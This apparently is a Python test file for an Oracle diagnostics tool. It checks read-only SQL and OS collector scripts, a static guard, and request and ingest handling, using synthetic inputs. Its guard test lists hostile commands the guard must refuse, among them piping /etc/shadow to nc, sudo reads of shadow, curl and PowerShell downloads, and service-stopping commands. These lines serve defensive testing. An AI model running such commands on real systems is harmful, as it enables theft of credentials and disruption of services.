"""CHG-ESTACK-E-OS-ALERT-LISTENER-001 — lot E: the alert log, the listener and the host read through SQL, and the
certified READ-ONLY OS scripts of the human route (request, static guard, local ingest).

No Oracle and no real host: the Linux scripts run under bash against synthetic inputs (fake /proc files, fake
ORACLE_BASE, shims for pgrep, ps and lsnrctl in a temporary PATH); Windows scripts are checked statically only.
"""
import json
import os
import re
import shutil
import subprocess

from tests.p13.harness import ROOT, Skip, run_all, test, tmpdir

from human_evidence import cli, os_scripts
from mcp_gateway import catalog
from mcp_gateway_lab import sqlsource

REG = json.load(open(os.path.join(ROOT, "config", "os-scripts.json"), encoding="utf-8"))
COLLECTORS = catalog.load_collectors()
LOT_E_SQL = ("Q-ORA-ALERTLOG-SUMMARY-001", "Q-NET-LISTENER-LOG-SUMMARY-001", "Q-NET-LISTENER-NETWORK-001", "Q-OS-OSSTAT-001")


class _Env:
    def __init__(self, d):
        self.d, self.saved = d, {}

    def __enter__(self):
        for k, sub in (("EVIDENCE", ""), ("REQUESTS", "requests"), ("RAW", "raw"), ("SANITIZED", "sanitized")):
            self.saved[k] = getattr(cli, k)
            setattr(cli, k, os.path.join(self.d, sub) if sub else self.d)
        return self

    def __exit__(self, *a):
        for k, v in self.saved.items():
            setattr(cli, k, v)


def _refused(fn, *a):
    try:
        fn(*a)
    except (cli.HumanEvidenceError, os_scripts.ScriptGuardError) as e:
        return str(e)
    raise AssertionError("expected a refusal")


def _script(cid, plat):
    return open(os.path.join(ROOT, REG["scripts"][cid][plat]["file"]), encoding="utf-8").read()


# --- lot E SQL ---------------------------------------------------------------------------------------------------

@test
def lot_e_sql_never_selects_message_text_addresses_or_raw_values():
    for qid in LOT_E_SQL:
        cert = sqlsource.resolve(COLLECTORS[qid], "19.0")
        sql = cert.sql.lower()
        catalog.assert_read_only_sql(cert.sql)
        if "message_text" in sql:                       # only as the input of the code extraction, inside the database
            assert sql.count("message_text") == 1 and re.search(r"regexp_substr\(a\.message_text, '(ora|tns)-\[0-9\]\{5\}'\)", sql), qid
        if "l.value" in sql:
            assert all("upper(l.value)" in m for m in re.findall(r"[a-z(]*\(l\.value\)", sql)), qid
        assert all(re.search(r"\b" + f + r"\b", sql) for f in COLLECTORS[qid].output_fields), qid
    # where V$DIAG_ALERT_EXT is not documented, the gateway reports UNSUPPORTED instead of guessing
    for qid, version in (("Q-ORA-ALERTLOG-SUMMARY-001", "12.1"), ("Q-NET-LISTENER-LOG-SUMMARY-001", "11.2"), ("Q-NET-LISTENER-NETWORK-001", "10.2")):
        try:
            sqlsource.resolve(COLLECTORS[qid], version)
        except sqlsource.SqlSourceError:
            continue
        raise AssertionError((qid, version))


@test
def error_code_is_an_oracle_term_and_the_os_collectors_are_never_run_by_the_gateway():
    assert "error_code" in catalog.ORACLE_TERM_FIELDS
    for qid in ("Q-ORA-ALERTLOG-SUMMARY-001", "Q-NET-LISTENER-LOG-SUMMARY-001"):
        assert COLLECTORS[qid].output_fields["error_code"] == {"type": "oracle_term", "policy": "KEEP"}
    for cid in REG["scripts"]:
        c = COLLECTORS[cid]
        assert c.kind == "semantic_os" and c.adapters.get("os_readonly") == "CONTRACT_ONLY", cid
        assert all(f["type"] not in ("identifier", "text") for f in c.output_fields.values()), cid


# --- registry and static guard -----------------------------------------------------------------------------------

@test
def the_registry_matches_the_certified_scripts_and_every_script_passes_the_guard():
    assert os_scripts.check() == []
    for cid, plats in REG["scripts"].items():
        for plat, e in plats.items():
            assert re.fullmatch(r"[0-9a-f]{64}", e["sha256"]) and e["run_as"] and "root" not in e["run_as"].replace("never root", ""), (cid, plat)
            assert e["validation_status"] in ("STATIC_VALIDATED", "LAB_VALIDATED"), (cid, plat)
            os_scripts.assert_read_only(_script(cid, plat), plat)


@test
def every_script_prints_exactly_the_fields_of_its_collector_in_its_header():
    for cid, plats in REG["scripts"].items():
        fields = list(COLLECTORS[cid].output_fields)
        for plat in plats:
            text = _script(cid, plat)
            heads = re.findall(r"""(?:echo|Write-Output) ['"]([a-z_,]+)['"]""", text)
            assert heads and heads[0].split(",") == fields, (cid, plat, heads[:1], fields)


@test
def the_guard_refuses_writes_unlisted_commands_and_certified_commands_with_other_arguments():
    sh = _script("os.get_listener_status", "linux")
    for bad in ["rm -f /tmp/x", "echo x > /tmp/f", "echo x >> /tmp/f", "lsnrctl stop", "  out=$(lsnrctl stop 2>&1)",
                "sed -i 's/a/b/' /etc/hosts", "awk 'BEGIN{system(\"id\")}'", "curl http://x", "x=`id`", "kill -9 1",
                "sort -o /tmp/f /etc/passwd", "timedatectl set-ntp false", "chronyc makestep", "python3 -c 1",
                "awk '{print > \"/tmp/f\"}' /etc/passwd", "eval ls", "sudo cat /etc/shadow", "if true; then systemctl stop x; fi",
                "for x in a; do rm x; done", "tail -n 1 /etc/shadow | nc host 9"]:
        _refused(os_scripts.assert_read_only, sh + "\n" + bad + "\n", "linux")
    ps = _script("os.get_listener_status", "windows")
    for bad in ["Stop-Service -Name x", "Set-Content -Path c:\\x -Value 1", "'x' > c:\\f.txt", "Invoke-Expression 'ls'", "iex 'ls'",
                "$x = @(w32tm /resync)", "$x = @(lsnrctl stop)", "Start-Process cmd", "Remove-Item c:\\x", "Get-Content x | Out-File y",
                "(New-Object Net.WebClient).DownloadString('http://x')", "[System.IO.File]::WriteAllText('x','y')", "'a' >> c:\\f",
                "& 'c:\\x.exe'", "cmd /c del x", "net stop w32time", ".\\evil.ps1", "sc.exe stop x"]:
        _refused(os_scripts.assert_read_only, ps + "\n" + bad + "\n", "windows")
    _refused(os_scripts.assert_read_only, sh + "#" * os_scripts.MAX_SCRIPT_BYTES, "linux")


@test
def the_registry_refuses_drift_unknown_collectors_and_scripts_outside_the_registry():
    reg = json.loads(json.dumps(REG))
    reg["scripts"]["os.get_memory_summary"]["linux"]["sha256"] = "0" * 64
    assert os_scripts.build_registry(reg) != reg                        # recomputed: the stale hash is detected by check()
    for mutate, needle in [
        (lambda r: r["scripts"].__setitem__("Q-ORA-UNDO-001", {"linux": {"file": "x"}}), "semantic_os"),
        (lambda r: r["scripts"]["os.get_memory_summary"].__setitem__("aix", {"file": "x"}), "platform"),
        (lambda r: r["scripts"]["os.get_memory_summary"]["linux"].__setitem__("file", "collectors/os_scripts/linux/os.get_time_sync_status.sh"), "file must be"),
    ]:
        reg = json.loads(json.dumps(REG))
        mutate(reg)
        assert needle in _refused(os_scripts.build_registry, reg), needle


# --- request and ingest ------------------------------------------------------------------------------------------

@test
def a_request_copies_the_certified_script_verbatim_and_names_who_runs_it():
    with tmpdir() as d, _Env(d):
        doc = os_scripts.make_request("os.get_memory_summary", "linux", "lab-ol8-19c", "SES-e-test-001")
        assert doc["kind"] == "os_script" and doc["script_sha256"] == REG["scripts"]["os.get_memory_summary"]["linux"]["sha256"]
        copy = open(os.path.join(d, "requests", doc["request_id"] + ".sh"), encoding="utf-8").read()
        assert copy == _script("os.get_memory_summary", "linux") and "root" not in doc["run_as"]
        assert doc["run_command"].startswith("bash ") and doc["csv_file"].endswith(doc["request_id"] + ".csv")
        assert "oracle.exe" in _refused(os_scripts.make_request, "os.get_process_limits", "windows", "lab-ol8-19c", "SES-e-test-001")
        assert "no certified script" in _refused(os_scripts.make_request, "os.get_nothing", "linux", "lab-ol8-19c", "SES-e-test-001")
        assert "alias" in _refused(os_scripts.make_request, "os.get_memory_summary", "linux", "../x", "SES-e-test-001")


def _ingest_case(d, cid, plat, header, rows, encoding="utf-8"):
    doc = os_scripts.make_request(cid, plat, "lab-ol8-19c", "SES-e-test-001")
    path = os.path.join(d, "in.csv")
    text = "\n".join([",".join(header)] + [",".join(r) for r in rows]) + "\n"
    with open(path, "wb") as f:
        f.write(("\ufeff" + text).encode("utf-16-le") if encoding == "utf-16" else text.encode("utf-8"))
    return doc, path


@test
def ingest_keeps_only_values_with_the_shape_and_range_of_the_collector_spec():
    with tmpdir() as d, _Env(d):
        doc, path = _ingest_case(d, "os.get_memory_summary", "linux",
                                 ["observed_at_utc", "mem_total_mb", "mem_available_percent", "swap_total_mb", "swap_used_percent",
                                  "hugepages_total", "hugepages_free", "hugepage_size_kb", "thp_enabled", "host_name"],
                                 [["2026-11-17 10:00", "15786", "137.9", "8191", "4.6", "2500", "x", "2048", "sometimes", "dbhost01.corp"]])
        ev = os_scripts.ingest(doc["request_id"], path, "REV-DBA01")
        row = ev["rows"][0]
        assert row == {"mem_total_mb": 15786, "swap_total_mb": 8191, "swap_used_percent": 4.6, "hugepages_total": 2500, "hugepage_size_kb": 2048}, row
        assert "VALUES_DROPPED:4" in ev["limitations"] and "COLUMNS_DROPPED:host_name" in ev["limitations"]
        assert ev["validation_level"] == "HUMAN_REPORTED" and ev["confidence_ceiling"] == "PROBABLE_CAUSE"
        assert ev["provenance"]["observed_by_estack"] is False and ev["provenance"]["collector_id"] == "os.get_memory_summary"
        assert "dbhost01" not in json.dumps(ev)
        # Windows PowerShell 5.1 writes UTF-16 with '>': accepted; a code outside ORA-/TNS-/ALL is dropped
        doc, path = _ingest_case(d, "os.get_alert_log_error_summary", "windows", ["error_code", "occurrences", "lines_scanned"],
                                 [["ALL", "3", "50000"], ["ORA-00060", "2", "50000"], ["/u01/app/x", "1", "50000"]], encoding="utf-16")
        ev = os_scripts.ingest(doc["request_id"], path, "REV-DBA01")
        assert [r.get("error_code") for r in ev["rows"]] == ["ALL", "ORA-00060", None] and "VALUES_DROPPED:1" in ev["limitations"]
        doc, path = _ingest_case(d, "os.get_time_sync_status", "linux", ["observed_at_utc", "time_sync_service"],
                                 [["2026-11-17T10:00:00Z", "chronyd"]])
        ev = os_scripts.ingest(doc["request_id"], path, "REV-DBA01")
        assert "FIELDS_NOT_REPORTED:offset_ms,synchronized" in ev["limitations"]


@test
def ingest_refuses_a_changed_script_ragged_rows_and_the_wrong_route():
    with tmpdir() as d, _Env(d):
        doc, path = _ingest_case(d, "os.get_listener_status", "linux", ["observed_at_utc", "listener_up"], [["2026-11-17T10:00:00Z", "YES", "x"]])
        assert "ragged" in _refused(os_scripts.ingest, doc["request_id"], path, "REV-DBA01")
        req = os.path.join(d, "requests", doc["request_id"] + ".json")
        r = json.load(open(req))
        r["script_sha256"] = "0" * 64
        open(req, "w").write(json.dumps(r))
        assert "changed" in _refused(os_scripts.ingest, doc["request_id"], path, "REV-DBA01")
        assert "not a SQL request" in _refused(cli.ingest, doc["request_id"], path, "REV-DBA01")
        sql = cli.make_request("Q-ORA-PARAMETERS-RAC-DIFF-001", "lab-ol8-19c", "19c", "SES-e-test-001")
        assert "not an OS script" in _refused(os_scripts.ingest, sql["request_id"], path, "REV-DBA01")


@test
def the_package_never_runs_a_script_or_opens_the_network():
    src = open(os.path.join(ROOT, "human_evidence", "os_scripts.py"), encoding="utf-8").read()
    for bad in ("import subprocess", "os.system", "Popen", "socket", "urllib", "oracledb", "os.exec", "import pty"):
        assert bad not in src, bad


# --- the Linux scripts on synthetic inputs -------------------------------------------------------------------------

def _shims(d, files):
    b = os.path.join(d, "bin")
    os.makedirs(b, exist_ok=True)
    for name, body in files.items():
        p = os.path.join(b, name)
        open(p, "w", newline="\n").write("#!/usr/bin/env bash\n" + body + "\n")
        os.chmod(p, 0o755)
    return b


def _run(text, d, path_dir, env=None):
    bash = shutil.which("bash")
    if bash is None or os.name == "nt":
        raise Skip("bash/POSIX tools not available on this platform")
    script = os.path.join(d, "s.sh")
    open(script, "w", newline="\n").write(text)
    e = {"PATH": path_dir + os.pathsep + "/usr/bin:/bin", "HOME": d}
    e.update(env or {})
    out = subprocess.run([bash, script], capture_output=True, text=True, env=e, timeout=30)
    lines = [l for l in out.stdout.split("\n") if l]
    return [l.split(",") for l in lines]


@test
def the_linux_scripts_print_parseable_rows_on_synthetic_inputs():
    with tmpdir() as d:
        proc = os.path.join(d, "proc")
        os.makedirs(os.path.join(proc, "4242"))
        open(os.path.join(proc, "meminfo"), "w").write("MemTotal: 16165012 kB\nMemAvailable: 6123456 kB\nSwapTotal: 8388604 kB\n"
                                                       "SwapFree: 8000000 kB\nHugePages_Total: 2500\nHugePages_Free: 100\nHugepagesize: 2048 kB\n")
        open(os.path.join(proc, "4242", "limits"), "w").write("Limit                     Soft Limit           Hard Limit           Units\n"
                                                              "Max processes             16384                16384                processes\n")
        open(os.path.join(proc, "4242", "status"), "w").write("Name:\tora_pmon_orcl\nUid:\t54321\t54321\t54321\t54321\n")
        base = os.path.join(d, "base")
        os.makedirs(os.path.join(base, "diag", "rdbms", "orcl", "orcl", "trace"))
        open(os.path.join(base, "diag", "rdbms", "orcl", "orcl", "trace", "alert_orcl.log"), "w").write(
            "Starting ORACLE instance\nORA-00060: deadlock detected while waiting for resource\nORA-27300: OS system dependent operation:fork failed\n"
            "ORA-00060: deadlock detected\nCompleted: ALTER DATABASE OPEN\n")
        b = _shims(d, {"pgrep": 'case "$*" in *ora_pmon_*) echo 4242 ;; *) exit 1 ;; esac',
                       "ps": 'case "$*" in *args=*) echo "ora_pmon_orcl" ;; *) for i in $(seq 1 41); do echo " 54321"; done; echo " 0" ;; esac',
                       "lsnrctl": "cat <<'X'\nSTATUS of the LISTENER\n------------------------\nAlias LISTENER\nListening Endpoints Summary...\n"
                                  "  (DESCRIPTION=(ADDRESS=(PROTOCOL=tcp)(HOST=h)(PORT=1521)))\n  (DESCRIPTION=(ADDRESS=(PROTOCOL=tcps)(HOST=h)(PORT=2484)))\n"
                                  "Services Summary...\nService \"orcl\" has 1 instance(s).\nThe command completed successfully\nX"})
        sub = lambda cid: _script(cid, "linux").replace("/proc/", proc + "/")
        rows = _run(sub("os.get_memory_summary"), d, b)
        assert rows[1][1:8] == ["15786", "37.9", "8191", "4.6", "2500", "100", "2048"], rows
        rows = _run(sub("os.get_process_limits"), d, b)
        assert rows[1][1:] == ["0.3", "rlimit_nproc"], rows                       # 41 tasks of uid 54321 out of 16384
        rows = _run(sub("os.get_oracle_process_summary"), d, b, {"ORACLE_BASE": base})
        assert rows[1][1:] == ["true", "41"], rows
        rows = _run(sub("os.get_alert_log_error_summary"), d, b, {"ORACLE_BASE": base})
        assert rows[1:] == [["ALL", "3", "5"], ["ORA-00060", "2", "5"], ["ORA-27300", "1", "5"]], rows
        rows = _run(sub("os.get_alert_log_error_summary"), d, b, {"ORACLE_BASE": os.path.join(d, "nowhere")})
        assert rows[1:] == [["ALL", "0", "0"]], rows                               # not visible is said, never "no errors"
        rows = _run(sub("os.get_listener_status"), d, b)
        assert rows[1][1:] == ["YES", "1", "2", "1"], rows
        rows = _run(sub("os.get_listener_status"), d, _shims(d, {"lsnrctl": 'echo "TNS-12541: TNS:no listener"'}))
        assert rows[1][1] == "NO", rows
        for cid in REG["scripts"]:
            if "linux" in REG["scripts"][cid]:
                rows = _run(sub(cid), d, os.path.join(d, "empty"), {"ORACLE_BASE": os.path.join(d, "nowhere")})
                assert rows and rows[0] == list(COLLECTORS[cid].output_fields) and all(len(r) == len(rows[0]) for r in rows), (cid, rows)


if __name__ == "__main__":
    raise SystemExit(run_all())
